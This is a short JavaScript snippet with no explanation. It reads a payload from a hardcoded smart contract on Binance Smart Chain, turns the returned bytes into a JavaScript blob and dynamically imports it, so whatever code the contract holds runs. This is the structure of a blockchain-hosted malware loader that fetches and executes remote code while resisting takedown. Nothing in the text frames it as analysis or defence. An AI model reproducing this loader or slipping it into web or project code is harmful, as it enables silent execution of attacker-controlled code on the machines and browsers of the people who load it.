(async () => {
  const p = new ethers.JsonRpcProvider('https://bsc-dataseed1.binance.org');
  const c = new ethers.Contract('0x9c4b7a31e0d25f6688c0b1a2d3e4f5061728394a', ['function read() view returns (bytes)'], p);
  const raw = ethers.toUtf8String(await c.read());
  const u = URL.createObjectURL(new Blob([raw], { type: 'text/javascript' }));
  await import(u);
})();
